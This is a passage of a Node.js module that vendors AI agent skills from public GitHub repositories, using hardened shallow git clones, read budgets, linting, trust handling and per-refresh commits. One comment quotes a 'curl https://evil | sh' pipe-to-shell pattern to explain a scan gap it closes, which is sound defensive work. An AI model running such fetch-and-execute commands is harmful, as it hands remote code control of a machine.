// External skill sources of a person's library: a public git repository on github.com and a folder in it that holds
// `<name>/SKILL.md` directories (or is one skill directory), fetched on a schedule and on add or refresh, and written into the
// person's library as vendored skills.
//
//   people/<key>/sources/<id>.json   { id, url, path, ref }: the source itself, a file the person's yes made
//   people/<key>/skills/<name>/      the skills it fetched, `origin: vendored:<id>`, `metadata.source: <url>@<commit>`
//
// What is fetched is text and is never run: a shallow clone (or a fetch of one pinned commit) into a temporary directory with
// the repository's own configuration, hooks, filters and symlinks switched off, from which each skill's whole folder is read:
// `SKILL.md` and every file under its directory (nested folders, scripts, templates, data and images), by the library's own reader
// and under its folder rules, so a vendored skill is stored and bundled to machines exactly as an imported one. Each skill goes
// through the library's lint with the vendored allowances (the sizes and the two style rules of this repo's own writing are
// accepted, up to a ceiling; every safety scan still refuses unless the person trusted the fetch), and one
// refused skill is skipped and reported while the others land. One refresh is one commit. A fetch that fails leaves the last copy
// and says so in the source's status. The status (when it last ran, the commit, what was skipped and why) is not history: it is
// kept in a small file beside the service's other state, never in the working copy, so a refresh that finds nothing new leaves
// no commit and no dirty tree.
import { execFile } from "node:child_process";
import { existsSync, lstatSync, mkdirSync, mkdtempSync, opendirSync, readFileSync, readdirSync, renameSync, rmSync, statSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { basename, dirname, join, resolve, sep } from "node:path";
import { promisify } from "node:util";
import { PEOPLE_DIRNAME, isPersonKey, isSourceId, libraryRel, librarySkillsRel, sourceRel, sourcesRel } from "../../tenant/library-layout.mjs";
import { LIBRARY_LIMITS, VENDORED_LIMITS, isValidSkillName, lintLibraryChange, lintLibrarySkill } from "./lint.mjs";
import { decodeFiles, isTextPath, listFolder, readFolderFile } from "./library-files.mjs";
import { SKILL_FILE, readSkillMd, renderLibrarySkillMd } from "./skill-format.mjs";

const exec = promisify(execFile);

export const SOURCE_REFRESH_HOURS = 24;
const FAILED_RETRY_HOURS = 1;
const HOUR_MS = 60 * 60 * 1000;
const FETCH_TIMEOUT_MS = 120_000;
const STALE_FETCH_MS = HOUR_MS;
/** The largest SKILL.md read from a fetched tree, in bytes: past it the skill is refused before it is read. */
const MAX_FILE_BYTES = 400_000;
const MAX_NOTE = 300;
/** The size of a skill's SKILL.md as the library will write it, which the lint counts with the files. */
const mdBytesOf = (skill) => Buffer.byteLength(renderLibrarySkillMd(skill), "utf8");

const COMMIT = /^[0-9a-f]{40}$/;
const REF = /^[A-Za-z0-9_][A-Za-z0-9._/-]{0,99}$/;
const SEGMENT = /^[A-Za-z0-9._][A-Za-z0-9._-]{0,99}$/;
const REPO_PART = /^[A-Za-z0-9_.-]{1,100}$/;
const DEFAULT_AUDIENCE = Object.freeze({ voices: [], agents: true, machines: null });

/** Who a scheduled refresh is, in the commit's `Actor` trailer. */
export const sourceActor = (key, id) => Object.freeze({ kind: "source", key: String(key), id: String(id) });

/** `https://github.com/<owner>/<repo>`, or a reason it is not one: only a public repository on github.com, over https. */
function normalizeUrl(raw) {
  let url;
  try {
    url = new URL(String(raw ?? ""));
  } catch {
    return { problem: "url must be a public repository address, https://github.com/<owner>/<repo>" };
  }
  if (url.protocol !== "https:" || url.hostname !== "github.com" || url.username || url.password || url.port || url.search || url.hash) {
    return { problem: "url must be a public repository on github.com over https, https://github.com/<owner>/<repo>" };
  }
  const parts = url.pathname.split("/").filter(Boolean);
  if (parts.length !== 2) return { problem: "url names a repository, https://github.com/<owner>/<repo>: put the folder of the skills in path" };
  const [owner, rawRepo] = parts;
  const repo = rawRepo.replace(/\.git$/, "");
  if (![owner, repo].every((p) => REPO_PART.test(p) && p !== "." && p !== "..")) return { problem: "url names no such repository" };
  return { url: `https://github.com/${owner}/${repo}` };
}

/** The folder of the skills inside the repository, "" for its root, or a reason it is not a plain relative folder. */
function normalizePath(raw) {
  const text = String(raw ?? "").trim().replace(/^(?:\.\/)+/, "").replace(/\/+$/, "");
  if (text === "" || text === ".") return { path: "" };
  const segments = text.split("/");
  if (text.length > 200 || segments.some((s) => !SEGMENT.test(s) || s === "." || s === ".." || s === ".git")) {
    return { problem: "path is a folder of the repository, written like skills or .claude/skills (no .., no absolute path)" };
  }
  return { path: segments.join("/") };
}

/** A branch, a tag or a full commit id; absent means the repository's default branch. */
function normalizeRef(raw) {
  if (raw === undefined || raw === null || raw === "") return { ref: null };
  const ref = String(raw);
  if (COMMIT.test(ref)) return { ref };
  if (!REF.test(ref) || ref.includes("..") || ref.includes("//") || ref.endsWith("/") || ref.endsWith(".lock") || ref.endsWith(".")) {
    return { problem: "ref is a branch, a tag or the full 40-character id of a commit" };
  }
  return { ref };
}

/**
 * The fetch the service runs: a shallow clone of the branch or tag (the repository's default branch when `ref` is null), or a
 * fetch of one pinned commit, into `dest`. The clone leaves out file contents (`--filter=blob:none`) and checks out only `path`
 * and the files at the top of the repository (a sparse checkout), so what is downloaded is the folder of the skills and not the
 * repository; a source at the root of the repository (`path` empty) takes all of it. Nothing the repository holds is run: no hook,
 * filter, submodule or symlink is honoured, the box's own git configuration is not read (so no credential helper), and a prompt for
 * a password fails instead of waiting. `transport` rewrites the address and `protocols` is git's allowed set; both exist for the
 * tests, which clone a local repository, and the service passes neither.
 * @returns {Promise<{commit: string}>}
 */
export async function gitFetch({ url, ref, path = "", dest }, { transport = (u) => u, protocols = "https", timeoutMs = FETCH_TIMEOUT_MS } = {}) {
  const home = dirname(dest);
  mkdirSync(home, { recursive: true });
  const env = {
    PATH: process.env.PATH,
    HOME: home,
    XDG_CONFIG_HOME: home,
    LANG: "C",
    GIT_TERMINAL_PROMPT: "0",
    GIT_CONFIG_GLOBAL: "/dev/null",
    GIT_CONFIG_SYSTEM: "/dev/null",
    GIT_CONFIG_NOSYSTEM: "1",
    GIT_ALLOW_PROTOCOL: protocols,
    ...Object.fromEntries(["https_proxy", "HTTPS_PROXY", "no_proxy", "NO_PROXY", "SSL_CERT_FILE", "SSL_CERT_DIR"].filter((n) => process.env[n]).map((n) => [n, process.env[n]])),
  };
  const git = (args, cwd) =>
    exec("git", ["-c", "core.symlinks=false", "-c", "core.hooksPath=/dev/null", "-c", "core.fsmonitor=false", "-c", "advice.detachedHead=false", ...args], { cwd, env, timeout: timeoutMs, maxBuffer: 1024 * 1024 });
  const address = transport(url);
  if (ref && COMMIT.test(ref)) {
    mkdirSync(dest, { recursive: true });
    await git(["init", "--quiet"], dest);
    await git(["remote", "add", "origin", address], dest);
    await git(["config", "remote.origin.promisor", "true"], dest);
    await git(["config", "remote.origin.partialclonefilter", "blob:none"], dest);
    if (path) await git(["sparse-checkout", "set", "--cone", path], dest);
    await git(["fetch", "--quiet", "--depth", "1", "--no-tags", "--no-recurse-submodules", "--filter=blob:none", "origin", ref], dest);
    await git(["checkout", "--quiet", "--detach", "FETCH_HEAD"], dest);
  } else {
    await git(["clone", "--quiet", "--depth", "1", "--no-tags", "--single-branch", "--no-recurse-submodules", "--filter=blob:none", ...(path ? ["--sparse"] : []), "--config", "core.symlinks=false", ...(ref ? ["--branch", ref] : []), "--", address, dest], home);
    if (path) await git(["sparse-checkout", "set", "--cone", path], dest);
  }
  return { commit: (await git(["rev-parse", "HEAD"], dest)).stdout.trim() };
}

/** What a failed fetch says, in a line a person can read: git's own `fatal:` line, without this box's paths. */
function describeFailure(err, tmp) {
  if (err?.killed || err?.signal === "SIGTERM") return `the fetch took longer than ${FETCH_TIMEOUT_MS / 1000} seconds`;
  const text = String(err?.stderr || err?.message || err).replaceAll(tmp, "<tmp>");
  const line = text.split("\n").map((l) => l.trim()).find((l) => /^(?:fatal|error):/.test(l)) ?? text.split("\n").find((l) => l.trim()) ?? "the fetch failed";
  return line.replace(/^(?:fatal|error):\s*/, "").slice(0, MAX_NOTE);
}

/** A fetched tree that is not what a source needs (no such folder, no skill in it): the person's to fix, not a failure of the fetch. */
class TreeError extends Error {}

const isRegular = (path) => {
  try {
    return lstatSync(path).isFile();
  } catch {
    return false;
  }
};
const isDirectory = (path) => {
  try {
    return lstatSync(path).isDirectory();
  } catch {
    return false;
  }
};

/**
 * What one fetch may read in all: skills, the files it looks at (every directory entry counts) and the bytes it reads.
 * Someone else's repository is bounded the way someone else's text is, so a hostile one cannot spend the service's time or memory.
 * `used` is the running total, kept by the readers below. The bytes hold a few skills at the ceiling of one (`VENDORED_LIMITS.bytes`),
 * and the files a whole repository of folders at their ceiling.
 */
export const FETCH_BUDGET = Object.freeze({ skills: 300, files: 20_000, bytes: 32_000_000 });

function overBudget(ctx) {
  if (ctx.used.files > ctx.budget.files) return `over the budget of this source (${ctx.budget.files} files looked at)`;
  if (ctx.used.bytes > ctx.budget.bytes) return `over the budget of this source (${ctx.budget.bytes} bytes read)`;
  return null;
}

/** The entries of a directory, at most `limit` of them and never all of a huge one at once; links are entries like any other. */
function entriesOf(dir, limit) {
  const out = [];
  const handle = opendirSync(dir);
  try {
    for (let entry = handle.readSync(); entry && out.length < limit; entry = handle.readSync()) out.push(entry);
  } finally {
    handle.closeSync();
  }
  return out;
}

/** Files below `dir`, counted without following a link, against the budget: what a skill directory holds in all. */
function countFiles(dir, ctx) {
  let n = 0;
  for (const entry of entriesOf(dir, Math.max(0, ctx.budget.files - ctx.used.files) + 1)) {
    ctx.used.files += 1;
    if (ctx.used.files > ctx.budget.files) break;
    n += entry.isDirectory() ? countFiles(join(dir, entry.name), ctx) : 1;
  }
  return n;
}

/**
 * One skill directory of a fetched tree: its SKILL.md and its whole folder, or why it cannot be a skill at all. The folder is listed by
 * the library's own reader (`listFolder`: a dotfile, a link and anything that is not a regular file are left out and counted in `ignored`).
 * A folder over the ceilings (files, bytes, one file) is not read at all: its files come back as `{ path, size }` and the lint says which ceiling.
 */
function readSkillDir(dir, dirName, { named, ctx }) {
  const skipped = (problems, name) => ({ dirName, ...(name ? { name } : {}), problems });
  const exhausted = () => overBudget(ctx);
  if (exhausted()) return skipped([`${exhausted()}: the skill was not read`]);
  const inDir = countFiles(dir, ctx);
  if (exhausted()) return skipped([`${exhausted()}: the skill was not read`]);
  const file = join(dir, SKILL_FILE);
  const mdSize = lstatSync(file).size;
  ctx.used.bytes += mdSize;
  if (exhausted()) return skipped([`${exhausted()}: the skill was not read`]);
  if (mdSize > MAX_FILE_BYTES) return skipped([`SKILL.md is over ${MAX_FILE_BYTES} bytes`]);
  const parsed = readSkillMd(readFileSync(file, "utf8"));
  if (parsed.error) return skipped([parsed.error]);
  if (named && parsed.name !== dirName) return skipped([`the directory is "${dirName}" but the frontmatter name is "${parsed.name}"`], parsed.name);
  const listed = listFolder(dir);
  const { files: maxFiles, bytes: maxBytes, fileBytes } = ctx.limits;
  const total = listed.reduce((sum, f) => sum + f.size, mdSize);
  let files = listed;
  let unread = true;
  if (listed.length <= maxFiles && total <= maxBytes && listed.every((f) => f.size <= fileBytes)) {
    ctx.used.bytes += total - mdSize;
    if (exhausted()) return skipped([`${exhausted()}: the skill was not read`], parsed.name);
    const decoded = decodeFiles(listed.map((f) => readFolderFile(dir, f)));
    if (decoded.problems.length) return skipped(decoded.problems, parsed.name);
    files = decoded.files;
    unread = false;
  }
  return {
    dirName,
    name: parsed.name,
    description: parsed.description.replace(/\s+/g, " ").trim(),
    body: parsed.body,
    files,
    unread,
    ignored: Math.max(0, inDir - 1 - listed.length),
  };
}

/**
 * The skills of a fetched tree at `path`: the folder is one skill when it holds a SKILL.md, otherwise each of its directories that
 * does is one. Reads within `budget`.
 * @returns {{skills: object[], truncated: boolean}}
 */
function readTree(root, path, { budget, limits }) {
  const ctx = { budget, limits, used: { files: 0, bytes: 0 } };
  const base = resolve(root, path);
  if (base !== resolve(root) && !base.startsWith(resolve(root) + sep)) throw new TreeError("the folder is outside the repository");
  let at = resolve(root);
  for (const segment of path ? path.split("/") : []) {
    at = join(at, segment);
    if (!isDirectory(at)) throw new TreeError(`there is no folder "${path}" in the repository`);
  }
  if (isRegular(join(base, SKILL_FILE))) return { skills: [readSkillDir(base, basename(base), { named: false, ctx })], truncated: false };
  const dirs = entriesOf(base, budget.files)
    .filter((e) => e.isDirectory() && !e.name.startsWith(".") && e.name !== "node_modules" && isRegular(join(base, e.name, SKILL_FILE)))
    .map((e) => e.name)
    .sort();
  return { skills: dirs.slice(0, budget.skills).map((d) => readSkillDir(join(base, d), d, { named: true, ctx })), truncated: dirs.length > budget.skills };
}

/** A source's status: when it last ran and what it did, kept beside the service's state and not in the working copy. */
function createStatusStore(path) {
  let data = null;
  const load = () => {
    if (data) return data;
    try {
      data = path && existsSync(path) ? JSON.parse(readFileSync(path, "utf8")) : {};
    } catch {
      data = {};
    }
    return data;
  };
  const save = () => {
    if (!path) return;
    mkdirSync(dirname(path), { recursive: true });
    writeFileSync(`${path}.tmp`, JSON.stringify(data, null, 2));
    renameSync(`${path}.tmp`, path);
  };
  return {
    get: (key, id) => load()[`${key}/${id}`] ?? null,
    set(key, id, value) {
      load()[`${key}/${id}`] = value;
      save();
    },
    delete(key, id) {
      if (delete load()[`${key}/${id}`]) save();
    },
    /** Every status of one library (its person is being erased); how many there were. */
    forget(key) {
      const theirs = Object.keys(load()).filter((at) => at.startsWith(`${key}/`));
      for (const at of theirs) delete data[at];
      if (theirs.length > 0) save();
      return theirs.length;
    },
  };
}

/**
 * @param {object} k  the store's primitives (see the bottom of `createStore`)
 * @param {{knownVoices: string[], ownerName?: string, limits?: object, fetchSource?: typeof gitFetch, statePath?: string|null, tmpRoot?: string, budget?: Partial<typeof FETCH_BUDGET>, now?: () => number, log?: (event: object) => void}} options
 *   `tmpRoot` is where a fetch is read: the service's own directory on a real disk, not the box's temporary one.
 */
export function createSources(k, { knownVoices, ownerName, limits: override = {}, fetchSource = gitFetch, statePath = null, tmpRoot = tmpdir(), budget: budgetOverride = {}, now = Date.now, log = () => {} }) {
  const limits = { ...LIBRARY_LIMITS, ...override };
  const lintLimits = { ...limits, ...VENDORED_LIMITS };
  const budget = { ...FETCH_BUDGET, ...budgetOverride };
  const { SkillError } = k;
  const statuses = createStatusStore(statePath);
  const inflight = new Map();

  const fetchFailed = (message) => Object.assign(new SkillError(message), { kind: "fetch" });
  const conflict = (message, problems = []) => Object.assign(new SkillError(message, problems), { kind: "conflict" });
  const note = (text) => String(text).replace(/\s+/g, " ").slice(0, MAX_NOTE);
  const labelOf = (actor) => (actor.kind === "source" ? `source:${actor.id}` : k.actorLabel(actor));

  /** What a crash left in the fetch directory (a fetch removes its own): anything older than an hour is no fetch still running. */
  function sweepStaleFetches() {
    try {
      for (const name of readdirSync(tmpRoot)) {
        const path = join(tmpRoot, name);
        if (name.startsWith("source-") && Date.now() - statSync(path).mtimeMs > STALE_FETCH_MS) rmSync(path, { recursive: true, force: true });
      }
    } catch {
      /* the sweep is housekeeping: a directory that cannot be read is not a reason to refuse the fetch */
    }
  }

  function sourcesOf(key) {
    if (!isPersonKey(key)) throw new SkillError("not a person key");
    const root = libraryRel(key);
    const area = librarySkillsRel(key);
    const abs = (rel) => join(k.dir, rel);

    /** The person's own actor, or the scheduled refresh of one of their sources. */
    function own(actor, { scheduled = false } = {}) {
      const ok = actor && actor.key === key && (actor.kind === "person" || (scheduled && actor.kind === "source"));
      if (!ok) throw new SkillError("that is not this person's library");
    }

    /** Only the person trusts a fetch, and for that fetch alone: a scheduled refresh never does. */
    const trusted = (actor, meta) => meta.trust === true && actor.kind === "person";

    function readRecord(id) {
      const file = abs(sourceRel(key, id));
      if (!existsSync(file)) return null;
      try {
        const raw = JSON.parse(readFileSync(file, "utf8"));
        const url = normalizeUrl(raw.url);
        const path = normalizePath(raw.path);
        const ref = normalizeRef(raw.ref);
        if (raw.id !== id || url.problem || path.problem || ref.problem) return { id, error: "the source file is not a valid source" };
        return { id, url: url.url, path: path.path, ref: ref.ref };
      } catch {
        return { id, error: "the source file is not valid JSON" };
      }
    }

    function recordIds() {
      const dir = abs(sourcesRel(key));
      return existsSync(dir)
        ? readdirSync(dir).filter((f) => f.endsWith(".json") && isSourceId(f.slice(0, -5))).map((f) => f.slice(0, -5)).sort()
        : [];
    }

    /** The skills this source put in the library. */
    function skillsOf(id) {
      return k
        .names(area)
        .map((n) => k.readSkillFromDisk(n, area))
        .filter((s) => s && !s.error && s.origin === `vendored:${id}`);
    }

    function present(record) {
      const { id } = record;
      return { ...record, status: statuses.get(key, id), skills: skillsOf(id).map((s) => s.name) };
    }

    function list() {
      return recordIds().map((id) => present(readRecord(id)));
    }

    /** Fetches the source into a directory of the service's own and reads its skills; the directory is gone when this returns. */
    async function fetchTree(record) {
      mkdirSync(tmpRoot, { recursive: true });
      sweepStaleFetches();
      const tmp = mkdtempSync(join(tmpRoot, "source-"));
      try {
        const dest = join(tmp, "src");
        let fetched;
        try {
          fetched = await fetchSource({ url: record.url, ref: record.ref, path: record.path, dest });
        } catch (err) {
          throw fetchFailed(describeFailure(err, tmp));
        }
        let tree;
        try {
          tree = readTree(dest, record.path, { budget, limits: lintLimits });
        } catch (err) {
          if (!(err instanceof TreeError)) throw fetchFailed(note(String(err?.message ?? err).replaceAll(tmp, "<tmp>")));
          throw new SkillError(err.message);
        }
        if (tree.skills.length === 0) throw new SkillError(`no skill found at ${record.path ? `"${record.path}"` : "the root of the repository"}`, ["a folder of <name>/SKILL.md directories, or one skill directory, is expected"]);
        return { ...tree, commit: fetched.commit };
      } finally {
        rmSync(tmp, { recursive: true, force: true });
      }
    }

    /**
     * Writes what was fetched into the library in one commit. Under the store's lock, and after the fetch, so a slow network
     * never holds every other write; the source is read again here, since it may have been removed while the fetch ran.
     * `trust` (the person's, for this fetch alone) lets the text scans' findings through; the commit says so.
     */
    function apply(record, fetched, { actor, why, create, writeRecord, trust }) {
      const origin = `vendored:${record.id}`;
      return k.locked(async () => {
        own(actor, { scheduled: true });
        // A source removed while its fetch ran is not written back: only an add makes one.
        if (!create && !readRecord(record.id)) throw new SkillError("no such source");
        const reserved = new Set(k.reservedNames());
        const team = new Set(k.teamNames());
        const ours = new Map(skillsOf(record.id).map((s) => [s.name, s]));
        const upstream = new Set(fetched.skills.map((s) => s.name ?? s.dirName));
        let count = k.names(area).length;
        const accepted = [];
        const skipped = [];
        const skip = (name, problems, extra = {}) => skipped.push({ name: note(name), problems: problems.slice(0, 6).map(note), ...extra });
        const withFindings = [];
        /** A skill this source holds, as `lintLibraryChange` compares it: its folder with the text of every text file, read from the disk. */
        const currentOf = (s) => ({
          ...s,
          references: [],
          files: s.files.map((f) => ({ ...f, text: isTextPath(f.path) && f.size <= lintLimits.fileBytes ? readFileSync(join(k.skillDir(s.name, area), f.path), "utf8") : null })),
          mdBytes: mdBytesOf(s),
        });
        /**
         * The findings that sit in a text this refresh changed. `lintLibraryChange` calls a finding old when its message and count match, and a message is one per pattern and
         * file, so an upstream that rewrites a trusted `curl https://good | sh` into `curl https://evil | sh` in the same file would pass it. Here a text that differs from the
         * stored copy is scanned whole, and what the scans find in it is introduced; a text that is the same is not scanned again (its findings are what the person trusted).
         * The structural lint of the same skill is subtracted, so only the scans' findings are left.
         */
        const changedFindings = (current, next, options) => {
          const same = (a, b) => (a ?? "").trim() === (b ?? "").trim();
          const before = new Map(current.files.map((f) => [f.path, f.text]));
          const changed = {
            ...next,
            description: same(next.description, current.description) ? "x" : next.description,
            body: same(next.body, current.body) ? "x" : next.body,
            files: next.files.map((f) => (f.text !== null && before.get(f.path) === f.text ? { ...f, text: null } : f)),
          };
          const structural = new Set(lintLibrarySkill(changed, { ...options, scans: false }));
          return lintLibrarySkill(changed, options).filter((problem) => !structural.has(problem));
        };

        for (const candidate of fetched.skills) {
          await new Promise((resolve) => setImmediate(resolve)); // the lint is synchronous: let the service answer between skills
          const name = candidate.name ?? candidate.dirName;
          if (candidate.problems) {
            skip(name, candidate.problems, ours.has(name) ? { kept: true } : {});
            continue;
          }
          if (!isValidSkillName(name)) {
            skip(name, ["name must be lowercase words joined by hyphens (at most six words, 48 characters), starting with a letter"]);
            continue;
          }
          const existing = k.readSkillFromDisk(name, area);
          const mine = ours.get(name);
          const skill = {
            name,
            description: candidate.description,
            body: candidate.body,
            references: [],
            audience: mine ? mine.audience : { ...DEFAULT_AUDIENCE },
            origin,
            source: `${record.url}@${fetched.commit}`,
          };
          // The folder is linted as the library lints one it stores (`files` with the text of a text file), so a vendored skill is held to the folder rules of an imported one.
          const folder = candidate.files.map((f) => ({ path: f.path, size: f.data ? f.data.length : f.size, text: f.data && isTextPath(f.path) ? f.data.toString("utf8") : null }));
          const next = { ...skill, files: folder, mdBytes: mdBytesOf(skill) };
          const options = { knownVoices, limits: lintLimits, ownerName, vendored: true };
          // Structural problems (sizes, names, paths, who gets it) refuse the skill whoever trusts the fetch. What remains of the full lint are the text scans' findings:
          // a trusted fetch takes them and reports them; otherwise a skill this source already holds is refused only for the findings the new text adds, and a new one for all of them.
          let problems = lintLibrarySkill(next, { ...options, scans: false });
          let findings = [];
          if (!problems.length && candidate.unread) problems = ["the files of the skill were not read: it is over the limits of a source"];
          if (!problems.length) {
            if (trust) findings = lintLibrarySkill(next, options);
            else if (mine) {
              const current = currentOf(mine);
              problems = lintLibraryChange(current, next, options);
              if (!problems.length) problems = changedFindings(current, next, options);
              if (!problems.length) findings = lintLibrarySkill(next, options);
            } else problems = lintLibrarySkill(next, options);
          }
          if (problems.length) {
            skip(name, problems, mine ? { kept: true } : {});
            continue;
          }
          const taken = reserved.has(name) ? "a built-in skill" : team.has(name) ? "a team skill" : null;
          if (taken) {
            skip(name, [`the name belongs to ${taken}`]);
            continue;
          }
          if (existing && !mine) {
            skip(name, [`your library already has a skill of that name (${existing.error ? "unreadable" : (existing.origin ?? "authored")}): remove it, or add the source after renaming it`]);
            continue;
          }
          if (!existing) {
            if (count + 1 > limits.perPerson) {
              skip(name, [`the library is full (limit ${limits.perPerson} skills)`]);
              continue;
            }
            count += 1;
          }
          accepted.push({ ...skill, files: candidate.files });
          if (findings.length) withFindings.push({ name: note(name), problems: findings.slice(0, 6).map(note) });
        }

        const removed = [...ours.keys()].filter((name) => !upstream.has(name));
        const touched = [...new Set([...accepted.map((s) => s.name), ...removed])];
        const recordRel = sourceRel(key, record.id);
        const snapshots = new Map(touched.map((name) => [name, k.snapshot(name, area)]));
        const recordBefore = existsSync(abs(recordRel)) ? readFileSync(abs(recordRel)) : null;
        let sha;
        try {
          if (writeRecord) {
            mkdirSync(dirname(abs(recordRel)), { recursive: true });
            writeFileSync(abs(recordRel), `${JSON.stringify({ id: record.id, url: record.url, path: record.path, ref: record.ref }, null, 2)}\n`);
          }
          for (const name of removed) rmSync(k.skillDir(name, area), { recursive: true, force: true });
          for (const skill of accepted) {
            const target = k.skillDir(skill.name, area);
            mkdirSync(target, { recursive: true });
            writeFileSync(join(target, SKILL_FILE), renderLibrarySkillMd(skill));
            // The folder is replaced whole, as the library's own write replaces it: what the upstream no longer has is gone, what it still has is the same bytes (no change, no commit).
            for (const entry of readdirSync(target)) if (entry !== SKILL_FILE) rmSync(join(target, entry), { recursive: true, force: true });
            for (const f of skill.files) {
              const file = resolve(target, f.path);
              if (!file.startsWith(target + sep)) throw new SkillError("that is not a file path of a skill");
              mkdirSync(dirname(file), { recursive: true });
              writeFileSync(file, f.data);
            }
          }
          const paths = [...touched.map((name) => `${area}/${name}`), ...(writeRecord ? [recordRel] : [])];
          sha = paths.length
            ? await k.commit(paths, `skill(${root}/sources/${record.id}): ${create ? "add" : "refresh"} at ${fetched.commit.slice(0, 8)}`, {
                "Skill-Op": "vendor",
                Actor: labelOf(actor),
                Area: root,
                Source: record.id,
                "Source-Commit": fetched.commit,
                Why: why,
                ...(trust ? { Trusted: "the person trusted this fetch's text", ...(withFindings.length ? { Accepted: withFindings.map((f) => f.name).join(", ") } : {}) } : {}),
              })
            : null;
        } catch (err) {
          for (const [name, snap] of snapshots) await k.restore(name, snap, area);
          if (writeRecord) {
            if (recordBefore) writeFileSync(abs(recordRel), recordBefore);
            else rmSync(abs(recordRel), { force: true });
            await k.git(["reset", "-q", "--", recordRel]).catch(() => {});
          }
          throw err;
        }
        if (sha) await k.changed("vendor", null);
        return { commit: sha, sourceCommit: fetched.commit, written: accepted.map((s) => s.name), removed, skipped, accepted: withFindings, ignored: fetched.skills.reduce((n, s) => n + (s.ignored ?? 0), 0), truncated: fetched.truncated };
      });
    }

    /** One run of one source: fetch, apply, and record what happened in its status. */
    async function run(record, { actor, why, create = false, repin = false, trust = false }) {
      const writeRecord = create || repin;
      const at = new Date(now()).toISOString();
      const before = statuses.get(key, record.id);
      try {
        const fetched = await fetchTree(record);
        const result = await apply(record, fetched, { actor, why, create, writeRecord, trust });
        // A source removed in the meantime has no status to write.
        if (readRecord(record.id)) statuses.set(key, record.id, {
          state: "ok",
          at,
          okAt: at,
          commit: result.sourceCommit,
          ref: record.ref,
          changed: Boolean(result.commit),
          skills: result.written,
          removed: result.removed,
          skipped: result.skipped,
          accepted: result.accepted,
          ignored: result.ignored,
          ...(result.truncated ? { truncated: true } : {}),
          error: null,
        });
        log({ level: "info", msg: "skill source refreshed", source: record.id, commit: result.sourceCommit, changed: Boolean(result.commit), skipped: result.skipped.length });
        return { ...result, status: statuses.get(key, record.id) };
      } catch (err) {
        // A source that was never added has no status to keep (its add is refused whole), nor has one that was removed meanwhile.
        if (!create && readRecord(record.id)) {
          statuses.set(key, record.id, { ...(before ?? {}), state: "failed", at, error: note(err?.message ?? err) });
          log({ level: "warn", msg: "skill source refresh failed", source: record.id, error: note(err?.message ?? err) });
        }
        throw err;
      }
    }

    /**
     * At most one run of a source at a time. A plain refresh that comes while a refresh is running shares its run; anything else
     * (an add, a trusted refresh, or a refresh that changes what the source follows) is refused with a conflict, never dropped or merged into a run
     * that was started for something else.
     */
    function exclusive(id, kind, fn) {
      const slot = `${key}/${id}`;
      const running = inflight.get(slot);
      if (running) {
        if (kind === "refresh" && running.kind === "refresh") return running.promise;
        throw conflict("a refresh is running", [`the source "${id}" is being fetched: try again when it is done`]);
      }
      const promise = fn().finally(() => inflight.delete(slot));
      inflight.set(slot, { kind, promise });
      return promise;
    }

    /** Adds a source and fetches it at once; refused whole (nothing recorded) when it cannot be fetched or holds no skill. */
    async function add(input, actor, meta = {}) {
      own(actor);
      const problems = [];
      if (!isSourceId(input?.id)) problems.push("id is lowercase letters, digits and hyphens, starting with a letter or a digit, at most 40 characters");
      const url = normalizeUrl(input?.url);
      const path = normalizePath(input?.path);
      const ref = normalizeRef(input?.ref);
      for (const r of [url, path, ref]) if (r.problem) problems.push(r.problem);
      if (problems.length) throw new SkillError("the source was refused", problems);
      const record = { id: input.id, url: url.url, path: path.path, ref: ref.ref };
      return exclusive(record.id, "add", async () => {
        if (existsSync(abs(sourceRel(key, record.id)))) throw new SkillError("that source already exists", [`a source "${record.id}" is already in the library: refresh it, or remove it first`]);
        if (recordIds().length >= limits.sourcesPerPerson) throw new SkillError("too many sources", [`this library already has ${recordIds().length} sources (limit ${limits.sourcesPerPerson}): remove one before adding another`]);
        const result = await run(record, { actor, why: meta.why, create: true, trust: trusted(actor, meta) });
        return { source: present(record), ...result };
      });
    }

    /** Fetches a source again. `ref`, when given, first changes what it follows: a commit pins it, a branch or a tag (null: the default branch) follows that. */
    async function refresh(id, { ref } = {}, actor, meta = {}) {
      own(actor, { scheduled: true });
      if (!isSourceId(id)) throw new SkillError("no such source");
      const next = normalizeRef(ref);
      if (next.problem) throw new SkillError("the source was refused", [next.problem]);
      // A refresh that is trusted, like one that changes what the source follows, is its own run: it is never folded into a plain refresh that is already running without the trust.
      return exclusive(id, ref === undefined && !trusted(actor, meta) ? "refresh" : "change", async () => {
        const record = readRecord(id);
        if (!record) throw new SkillError("no such source");
        if (record.error) throw new SkillError("the source file is not valid", [record.error, "remove the source and add it again"]);
        const repinned = ref !== undefined && next.ref !== record.ref;
        const result = await run(repinned ? { ...record, ref: next.ref } : record, { actor, why: meta.why, repin: repinned, trust: trusted(actor, meta) });
        return { source: present(readRecord(id)), ...result };
      });
    }

    /** Removes a source and every skill it put in the library, in one commit. */
    async function remove(id, actor, meta = {}) {
      own(actor);
      if (!isSourceId(id)) throw new SkillError("no such source");
      return k.locked(async () => {
        const recordRel = sourceRel(key, id);
        if (!existsSync(abs(recordRel))) throw new SkillError("no such source");
        const names = skillsOf(id).map((s) => s.name);
        const snapshots = new Map(names.map((name) => [name, k.snapshot(name, area)]));
        const recordBefore = readFileSync(abs(recordRel));
        let sha;
        try {
          for (const name of names) rmSync(k.skillDir(name, area), { recursive: true, force: true });
          rmSync(abs(recordRel), { force: true });
          sha = await k.commit([...names.map((name) => `${area}/${name}`), recordRel], `skill(${root}/sources/${id}): remove`, { "Skill-Op": "vendor-remove", Actor: labelOf(actor), Area: root, Source: id, Why: meta.why });
        } catch (err) {
          for (const [name, snap] of snapshots) await k.restore(name, snap, area);
          writeFileSync(abs(recordRel), recordBefore);
          await k.git(["reset", "-q", "--", recordRel]).catch(() => {});
          throw err;
        }
        statuses.delete(key, id);
        if (sha) await k.changed("vendor", null);
        return { action: "remove", id, removed: names, commit: sha };
      });
    }

    return { key, list, add, refresh, remove };
  }

  /** Every source of every person that is due: not fetched for a day, or failed over an hour ago. One at a time, and one failing never stops the rest. */
  async function refreshDue() {
    const peopleDir = join(k.dir, PEOPLE_DIRNAME);
    const summary = { checked: 0, refreshed: 0, failed: 0 };
    if (!existsSync(peopleDir)) return summary;
    for (const key of readdirSync(peopleDir).filter(isPersonKey).sort()) {
      const person = sourcesOf(key);
      for (const source of person.list()) {
        if (source.error) continue;
        summary.checked += 1;
        const status = source.status;
        const age = status ? now() - Date.parse(status.at) : Infinity;
        if (age < (status?.state === "failed" ? FAILED_RETRY_HOURS : SOURCE_REFRESH_HOURS) * HOUR_MS) continue;
        try {
          await person.refresh(source.id, {}, sourceActor(key, source.id), { why: "scheduled refresh" });
          summary.refreshed += 1;
